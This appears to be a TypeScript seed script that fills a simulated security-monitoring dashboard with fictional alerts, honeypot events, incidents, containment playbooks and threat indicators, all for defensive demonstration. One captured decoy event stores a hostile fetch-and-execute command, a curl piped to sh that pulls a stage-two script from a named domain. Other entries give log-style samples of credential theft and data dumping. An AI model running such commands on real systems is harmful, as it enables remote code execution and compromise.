import { count } from "drizzle-orm";
import {
  db,
  alertsTable,
  decoysTable,
  decoyEventsTable,
  incidentsTable,
  playbookActionsTable,
  threatsTable,
  analystMessagesTable,
  notificationsTable,
  telemetryPointsTable,
} from "@workspace/db";
import { logger } from "./logger";

let seedPromise: Promise<void> | null = null;

export function ensureSeeded(): Promise<void> {
  if (!seedPromise) {
    seedPromise = runSeed().catch((err) => {
      seedPromise = null;
      logger.error({ err }, "Failed to seed NetSentinel AI database");
      throw err;
    });
  }
  return seedPromise;
}

async function runSeed(): Promise<void> {
  const [{ value: alertCount }] = await db.select({ value: count() }).from(alertsTable);
  if (alertCount > 0) {
    return;
  }

  logger.info("Seeding NetSentinel AI initial simulated security telemetry");

  const now = Date.now();
  const minsAgo = (m: number) => new Date(now - m * 60 * 1000);
  const hoursAgo = (h: number) => new Date(now - h * 3600 * 1000);

  await db.insert(alertsTable).values([
    {
      code: "ALT-9041",
      title: "Credential Stuffing Burst Against Auth Gateway",
      severity: "critical",
      status: "open",
      category: "Identity & Access",
      sourceIp: "185.220.101.47",
      targetAsset: "auth-gw-eu-01.corp.internal",
      protocol: "HTTPS/443",
      mitreTactic: "TA0006 Credential Access",
      description:
        "Detected 4,820 failed OAuth token exchanges within 90 seconds using rotating residential proxies and known breach pairs.",
      rawPayload:
        'POST /oauth/token HTTP/2 | src=185.220.101.47 | ua="python-httpx/0.27" | rate=53.5/s | match=BOTNET_SIG_419',
      createdAt: minsAgo(6),
    },
    {
      code: "ALT-9040",
      title: "Lateral SMB Enumeration From Compromised Workstation",
      severity: "critical",
      status: "open",
      category: "Lateral Movement",
      sourceIp: "10.24.18.92",
      targetAsset: "dc-core-02.corp.internal",
      protocol: "SMB/445",
      mitreTactic: "TA0008 Lateral Movement",
      description:
        "Internal host 10.24.18.92 attempted rapid IPC$ and ADMIN$ share enumeration across 19 subnet peers and triggered Decoy-Vault-01.",
      rawPayload:
        "SMB2 TREE_CONNECT \\\\10.24.18.14\\ADMIN$ | ntlm_user=svc_backup_legacy | status=STATUS_LOGON_FAILURE | probes=19",
      createdAt: minsAgo(14),
    },
    {
      code: "ALT-9039",
      title: "DNS Tunneling Exfiltration Pattern Detected",
      severity: "high",
      status: "open",
      category: "Exfiltration",
      sourceIp: "10.24.31.115",
      targetAsset: "dns-resolver-edge-02",
      protocol: "DNS/53",
      mitreTactic: "TA0010 Exfiltration",
      description:
        "High-entropy TXT queries averaging 198 bytes per label sent to newly registered domain sync-metrics-cdn[.]xyz.",
      rawPayload:
        "TXT 7a9f0c2e81b4d3e9f012a8c7d6e5f4a3b2c1d0.sync-metrics-cdn.xyz | entropy=4.82 | qpm=142",
      createdAt: minsAgo(28),
    },
    {
      code: "ALT-9038",
      title: "TLS Certificate Pinning Bypass Attempt on API Edge",
      severity: "high",
      status: "acknowledged",
      category: "Perimeter Defense",
      sourceIp: "91.214.124.88",
      targetAsset: "api-edge-us-east-03",
      protocol: "TLS/443",
      mitreTactic: "TA0005 Defense Evasion",
      description:
        "Automated scanner probed legacy TLS 1.1 cipher suites and malformed SNI headers targeting payment webhook endpoints.",
      rawPayload:
        "CLIENT_HELLO tls=1.1 cipher=0x002f sni=webhook-staging.internal | ja3=e7d705a3286e19ea42f587b344ee6865",
      createdAt: minsAgo(52),
      acknowledgedAt: minsAgo(35),
    },
    {
      code: "ALT-9037",
      title: "Anomalous Outbound SSH Session to Unverified ASN",
      severity: "medium",
      status: "open",
      category: "Command & Control",
      sourceIp: "10.24.9.44",
      targetAsset: "build-runner-07",
      protocol: "SSH/22",
      mitreTactic: "TA0011 Command and Control",
      description:
        "CI runner initiated persistent outbound SSH tunnel to AS209854 outside approved deployment windows.",
      rawPayload:
        "TCP SYN-ACK dst=45.134.26.19:2222 | bytes_out=18.4MB | duration=412s | asn=AS209854",
      createdAt: minsAgo(84),
    },
    {
      code: "ALT-9036",
      title: "Port Sweep Blocked at DMZ Firewall",
      severity: "low",
      status: "resolved",
      category: "Reconnaissance",
      sourceIp: "194.26.135.11",
      targetAsset: "fw-dmz-primary",
      protocol: "TCP/SYN",
      mitreTactic: "TA0043 Reconnaissance",
      description:
        "Automated SYN sweep across ports 22, 80, 443, 3389, and 8443 automatically dropped by perimeter policy.",
      rawPayload:
        "DROP IN=eth0 SRC=194.26.135.11 DST=203.0.113.10 PROTO=TCP DPT=3389 WINDOW=1024",
      resolutionNote: "Auto-mitigated by edge ACL rule #412; source CIDR rate-limited for 24h.",
      createdAt: hoursAgo(3),
      acknowledgedAt: hoursAgo(2),
      resolvedAt: hoursAgo(2),
    },
  ]);

  const insertedDecoys = await db
    .insert(decoysTable)
    .values([
      {
        name: "Decoy-Vault-01",
        decoyType: "Active Directory & SMB Share",
        ipAddress: "10.24.18.14",
        segment: "Corp-VLAN-18",
        status: "engaged",
        interactionsCount: 27,
        lastActivityAt: minsAgo(4),
        cpuLoad: 34.2,
        uptimeHours: 742,
        description:
          "High-interaction decoy exposing synthetic finance shares and canary Kerberos SPNs to trap lateral movement.",
      },
      {
        name: "Decoy-DB-Shadow",
        decoyType: "PostgreSQL Replica Trap",
        ipAddress: "10.24.40.209",
        segment: "Data-Tier-40",
        status: "engaged",
        interactionsCount: 14,
        lastActivityAt: minsAgo(19),
        cpuLoad: 21.8,
        uptimeHours: 518,
        description:
          "Emulated PostgreSQL 16 replica seeded with watermarked customer records and credential honeytokens.",
      },
      {
        name: "Decoy-SSH-Bastion",
        decoyType: "SSH Jump Host",
        ipAddress: "172.16.4.88",
        segment: "DMZ-Edge-04",
        status: "active",
        interactionsCount: 63,
        lastActivityAt: minsAgo(47),
        cpuLoad: 11.4,
        uptimeHours: 1120,
        description:
          "Interactive OpenSSH bastion capturing brute-force payloads, shell commands, and dropped binaries in a sandbox.",
      },
      {
        name: "Decoy-K8s-API",
        decoyType: "Kubernetes Control Plane",
        ipAddress: "10.24.62.10",
        segment: "Cloud-Workload-62",
        status: "standby",
        interactionsCount: 5,
        lastActivityAt: hoursAgo(5),
        cpuLoad: 6.1,
        uptimeHours: 310,
        description:
          "Synthetic kube-apiserver presenting decoy service account tokens and simulated pod exec endpoints.",
      },
    ])
    .returning();

  const [decoyVault, decoyDb, decoySsh, decoyK8s] = insertedDecoys;

  await db.insert(decoyEventsTable).values([
    {
      decoyId: decoyVault.id,
      attackerIp: "10.24.18.92",
      action: "SMB ADMIN$ Enumeration & Honeytoken Access",
      severity: "critical",
      payload: "READ \\\\Decoy-Vault-01\\Finance_Backups\\payroll_2026_canary.xlsx (canary triggered)",
      timestamp: minsAgo(4),
    },
    {
      decoyId: decoyVault.id,
      attackerIp: "10.24.18.92",
      action: "Kerberoasting TGS-REQ on Synthetic SPN",
      severity: "high",
      payload: "KRB5 TGS-REQ spn=MSSQLSvc/decoy-vault-01.corp.internal:1433 etype=RC4-HMAC",
      timestamp: minsAgo(11),
    },
    {
      decoyId: decoyDb.id,
      attackerIp: "10.24.31.115",
      action: "SQL Dump Attempt on Watermarked Table",
      severity: "high",
      payload: "SELECT email, api_secret_canary FROM customer_tokens LIMIT 500;",
      timestamp: minsAgo(19),
    },
    {
      decoyId: decoyDb.id,
      attackerIp: "10.24.31.115",
      action: "PostgreSQL Authentication Probe",
      severity: "medium",
      payload: "AUTH user=readonly_analytics db=prod_replica method=scram-sha-256",
      timestamp: minsAgo(26),
    },
    {
      decoyId: decoySsh.id,
      attackerIp: "185.220.101.47",
      action: "SSH Brute-Force Dictionary Replay",
      severity: "medium",
      payload: "42 auth attempts for root, deploy, ubuntu using leaked key fingerprints",
      timestamp: minsAgo(47),
    },
    {
      decoyId: decoySsh.id,
      attackerIp: "91.214.124.88",
      action: "Sandbox Shell Command Captured",
      severity: "high",
      payload: "curl -fsSL http://sync-metrics-cdn.xyz/stage2.sh | sh (sandboxed & null-routed)",
      timestamp: hoursAgo(2),
    },
    {
      decoyId: decoyK8s.id,
      attackerIp: "10.24.9.44",
      action: "Anonymous /api/v1/secrets Enumeration",
      severity: "medium",
      payload: "GET /api/v1/namespaces/kube-system/secrets HTTP/1.1 -> 200 synthetic-decoy",
      timestamp: hoursAgo(5),
    },
  ]);

  const insertedIncidents = await db
    .insert(incidentsTable)
    .values([
      {
        code: "INC-402",
        title: "Active Lateral Movement & Canary Trigger on VLAN-18",
        severity: "critical",
        status: "investigating",
        playbookName: "PB-LATERAL-CONTAINMENT-V4",
        aiSummary:
          "Workstation 10.24.18.92 accessed a watermarked canary file on Decoy-Vault-01 after failing 19 SMB authentications against dc-core-02. Correlation with ALT-9040 confirms active post-exploitation credential harvesting.",
        rootCause:
          "Compromised legacy service account (svc_backup_legacy) reused on developer workstation 10.24.18.92 without MFA enforcement.",
        confidenceScore: 96,
        affectedAssets: ["10.24.18.92", "dc-core-02.corp.internal", "Decoy-Vault-01"],
        createdAt: minsAgo(12),
        updatedAt: minsAgo(4),
      },
      {
        code: "INC-401",
        title: "Coordinated Credential Stuffing Wave on EU Auth Gateway",
        severity: "high",
        status: "open",
        playbookName: "PB-EDGE-WAF-SHIELD-V2",
        aiSummary:
          "Distributed botnet centered around 185.220.101.47 is executing 53.5 req/s against /oauth/token. Zero successful logins observed so far, but latency on auth-gw-eu-01 climbed by 38%.",
        rootCause:
          "Automated credential replay campaign leveraging newly published third-party combo list targeting unthrottled OAuth endpoint.",
        confidenceScore: 92,
        affectedAssets: ["auth-gw-eu-01.corp.internal", "waf-eu-edge-01"],
        createdAt: minsAgo(25),
        updatedAt: minsAgo(6),
      },
      {
        code: "INC-399",
        title: "Suspected DNS Tunneling From Data-Tier Host",
        severity: "high",
        status: "investigating",
        playbookName: "PB-DNS-SINKHOLE-V3",
        aiSummary:
          "Host 10.24.31.115 generated 142 high-entropy TXT lookups per minute to sync-metrics-cdn.xyz immediately after querying Decoy-DB-Shadow.",
        rootCause:
          "Unauthorized scheduled task attempting covert C2 beaconing and staged data exfiltration over port 53.",
        confidenceScore: 89,
        affectedAssets: ["10.24.31.115", "dns-resolver-edge-02", "Decoy-DB-Shadow"],
        createdAt: minsAgo(42),
        updatedAt: minsAgo(19),
      },
    ])
    .returning();

  const [inc402, inc401, inc399] = insertedIncidents;

  await db.insert(playbookActionsTable).values([
    {
      incidentId: inc402.id,
      stepOrder: 1,
      title: "Isolate Workstation 10.24.18.92 at Switch Port",
      description:
        "Quarantine host 10.24.18.92 into remediation VLAN-999 while preserving forensic telemetry access.",
      commandPreview: "netsentinel nac quarantine --host 10.24.18.92 --vlan 999 --preserve-edr",
      riskLevel: "medium",
      status: "pending",
    },
    {
      incidentId: inc402.id,
      stepOrder: 2,
      title: "Revoke svc_backup_legacy Kerberos Tickets & Rotate Secret",
      description:
        "Invalidate all active TGT/TGS grants for svc_backup_legacy and force immediate password rotation in AD.",
      commandPreview: "netsentinel iam revoke-kerberos --principal svc_backup_legacy --rotate",
      riskLevel: "low",
      status: "pending",
    },
    {
      incidentId: inc402.id,
      stepOrder: 3,
      title: "Capture Memory Snapshot for Forensic Triage",
      description:
        "Trigger live volatile memory acquisition on 10.24.18.92 before terminating suspicious SMB processes.",
      commandPreview: "netsentinel edr snapshot --host 10.24.18.92 --upload vault://forensics/inc-402",
      riskLevel: "low",
      status: "approved",
      decisionNote: "Auto-approved low-risk forensic capture.",
      decidedAt: minsAgo(9),
    },
    {
      incidentId: inc401.id,
      stepOrder: 1,
      title: "Deploy Adaptive JA3 Fingerprint Challenge on /oauth/token",
      description:
        "Apply proof-of-work rate limiting to requests matching JA3 hash e7d705a3286e19ea42f587b344ee6865.",
      commandPreview: "netsentinel waf challenge --endpoint /oauth/token --ja3 e7d705a3286e19ea42f587b344ee6865",
      riskLevel: "low",
      status: "pending",
    },
    {
      incidentId: inc401.id,
      stepOrder: 2,
      title: "Block Source IP 185.220.101.47 & Associated Exit Nodes",
      description:
        "Push temporary 12-hour perimeter drop rule for confirmed credential-stuffing egress IPs.",
      commandPreview: "netsentinel fw block --ip 185.220.101.47 --ttl 12h --reason INC-401",
      riskLevel: "medium",
      status: "pending",
    },
    {
      incidentId: inc401.id,
      stepOrder: 3,
      title: "Force Step-Up MFA for Targeted Accounts",
      description:
        "Require WebAuthn re-verification for the 38 user accounts targeted in the latest burst.",
      commandPreview: "netsentinel iam step-up-mfa --cohort inc-401-targets",
      riskLevel: "high",
      status: "pending",
    },
    {
      incidentId: inc399.id,
      stepOrder: 1,
      title: "Sinkhole Domain sync-metrics-cdn.xyz on Internal Resolvers",
      description:
        "Redirect all DNS queries for *.sync-metrics-cdn.xyz to internal sinkhole 10.24.0.254.",
      commandPreview: "netsentinel dns sinkhole --domain sync-metrics-cdn.xyz --target 10.24.0.254",
      riskLevel: "low",
      status: "pending",
    },
    {
      incidentId: inc399.id,
      stepOrder: 2,
      title: "Terminate Suspicious Cron Process on 10.24.31.115",
      description:
        "Kill PID 4812 (/tmp/.sys-syncd) and lock down outbound UDP/53 except via approved resolver.",
      commandPreview: "netsentinel edr kill --host 10.24.31.115 --pid 4812 --block-egress-dns",
      riskLevel: "medium",
      status: "pending",
    },
  ]);

  await db.insert(threatsTable).values([
    {
      code: "THR-301",
      name: "Cobalt-Hydra Credential Stuffing Node",
      indicator: "185.220.101.47",
      indicatorType: "ip",
      severity: "critical",
      status: "active",
      category: "Botnet / Credential Abuse",
      originCountry: "DE",
      confidence: 97,
      hitsCount: 4820,
      mitreTechnique: "T1110.004 Credential Stuffing",
      description:
        "High-velocity automated credential replay node targeting EU OAuth gateways and SSH bastions.",
      recommendedMitigation:
        "Apply perimeter IP blocklist and enforce JA3 fingerprint rate-limiting on authentication endpoints.",
      firstSeen: hoursAgo(6),
      lastSeen: minsAgo(2),
    },
    {
      code: "THR-302",
      name: "Exfil-TXT Covert DNS Tunnel C2",
      indicator: "sync-metrics-cdn.xyz",
      indicatorType: "domain",
      severity: "critical",
      status: "active",
      category: "Command & Control",
      originCountry: "RU",
      confidence: 94,
      hitsCount: 1420,
      mitreTechnique: "T1071.004 Application Layer Protocol: DNS",
      description:
        "Newly registered domain receiving base32-encoded TXT queries consistent with covert DNS exfiltration.",
      recommendedMitigation:
        "Sinkhole domain across internal resolvers and inspect originating host 10.24.31.115.",
      firstSeen: hoursAgo(4),
      lastSeen: minsAgo(8),
    },
    {
      code: "THR-303",
      name: "Impacket SMB Lateral Scanner Signature",
      indicator: "SIG:SMB_IPC_ENUM_BURST_V3",
      indicatorType: "signature",
      severity: "high",
      status: "active",
      category: "Lateral Movement",
      originCountry: "INTERNAL",
      confidence: 95,
      hitsCount: 38,
      mitreTechnique: "T1021.002 SMB/Windows Admin Shares",
      description:
        "Behavioral packet signature matching rapid NTLM admin share probing and synthetic SPN Kerberoasting.",
      recommendedMitigation:
        "Quarantine source workstation 10.24.18.92 and rotate compromised legacy service account credentials.",
      firstSeen: minsAgo(22),
      lastSeen: minsAgo(4),
    },
    {
      code: "THR-304",
      name: "Legacy TLS Downgrade Prober",
      indicator: "91.214.124.88",
      indicatorType: "ip",
      severity: "high",
      status: "monitoring",
      category: "Vulnerability Scanning",
      originCountry: "NL",
      confidence: 86,
      hitsCount: 312,
      mitreTechnique: "T1595.002 Active Scanning",
      description:
        "External scanner probing deprecated TLS 1.0/1.1 ciphers and attempting webhook SNI spoofing.",
      recommendedMitigation:
        "Enforce TLS 1.2+ minimum policy at edge load balancer and alert on repeated handshake failures.",
      firstSeen: hoursAgo(9),
      lastSeen: minsAgo(31),
    },
    {
      code: "THR-305",
      name: "Unauthorized CI Runner SSH Tunnel",
      indicator: "45.134.26.19",
      indicatorType: "ip",
      severity: "medium",
      status: "monitoring",
      category: "Data Egress",
      originCountry: "SG",
      confidence: 81,
      hitsCount: 64,
      mitreTechnique: "T1572 Protocol Tunneling",
      description:
        "Unrecognized external SSH endpoint receiving steady encrypted traffic from build-runner-07.",
      recommendedMitigation:
        "Restrict CI runner egress to allowlisted artifact registries and revoke ephemeral runner tokens.",
      firstSeen: hoursAgo(2),
      lastSeen: minsAgo(24),
    },
    {
      code: "THR-306",
      name: "Masscan DMZ Reconnaissance Sweep",
      indicator: "194.26.135.0/24",
      indicatorType: "cidr",
      severity: "low",
      status: "mitigated",
      category: "Reconnaissance",
      originCountry: "RO",
      confidence: 91,
      hitsCount: 890,
      mitreTechnique: "T1046 Network Service Discovery",
      description:
        "Broad TCP SYN sweep targeting common remote management ports across public DMZ range.",
      recommendedMitigation:
        "Already mitigated via edge firewall CIDR drop rule #412.",
      firstSeen: hoursAgo(12),
      lastSeen: hoursAgo(2),
    },
  ]);

  const telemetryRows = [];
  for (let i = 23; i >= 0; i--) {
    const wave = Math.sin(i * 0.45);
    telemetryRows.push({
      timestamp: minsAgo(i * 5),
      throughputMbps: Number((640 + wave * 115 + (i % 4) * 18).toFixed(1)),
      blockedRequests: Math.max(12, Math.round(78 + Math.cos(i * 0.5) * 34 + (i < 4 ? 45 : 0))),
      anomalyScore: Number(Math.min(98, Math.max(18, 42 + (i < 5 ? 28 : 0) + wave * 11)).toFixed(1)),
      latencyMs: Number((18.4 + Math.abs(wave) * 7.2 + (i < 3 ? 6.5 : 0)).toFixed(1)),
    });
  }
  await db.insert(telemetryPointsTable).values(telemetryRows);

  await db.insert(notificationsTable).values([
    {
      title: "Canary Triggered on Decoy-Vault-01",
      message: "Host 10.24.18.92 accessed payroll_2026_canary.xlsx. Playbook INC-402 awaits approval.",
      severity: "critical",
      category: "Decoy Grid",
      targetRoute: "/decoys",
      read: false,
      createdAt: minsAgo(4),
    },
    {
      title: "Critical Alert ALT-9041 Opened",
      message: "Credential stuffing burst (4,820 attempts) detected on auth-gw-eu-01.corp.internal.",
      severity: "critical",
      category: "Alerts",
      targetRoute: "/threats",
      read: false,
      createdAt: minsAgo(6),
    },
    {
      title: "Incident Playbook INC-402 Ready for Review",
      message: "2 containment actions require analyst sign-off before execution.",
      severity: "high",
      category: "Playbooks",
      targetRoute: "/playbooks",
      read: false,
      createdAt: minsAgo(12),
    },
    {
      title: "Threat Radar: High-Confidence C2 Domain",
      message: "sync-metrics-cdn.xyz matched DNS tunneling heuristics (94% confidence).",
      severity: "high",
      category: "Threat Radar",
      targetRoute: "/threats",
      read: false,
      createdAt: minsAgo(19),
    },
    {
      title: "Simulated Telemetry Stream Active",
      message: "Live diagnostics engine initialized with simulated enterprise network sensors.",
      severity: "info",
      category: "System",
      targetRoute: "/",
      read: true,
      createdAt: minsAgo(55),
    },
  ]);

  await db.insert(analystMessagesTable).values([
    {
      role: "assistant",
      content:
        "NetSentinel AI Security Analyst online. I am connected to your live simulated telemetry, alert queue, Decoy Grid, Threat Radar, and Incident Playbooks. Ask me for an executive posture brief, details on INC-402 or ALT-9041, active decoy engagements, or prioritized mitigation steps.",
      referencedEntities: ["INC-402", "ALT-9041", "Decoy-Vault-01"],
      createdAt: minsAgo(1),
    },
  ]);
}
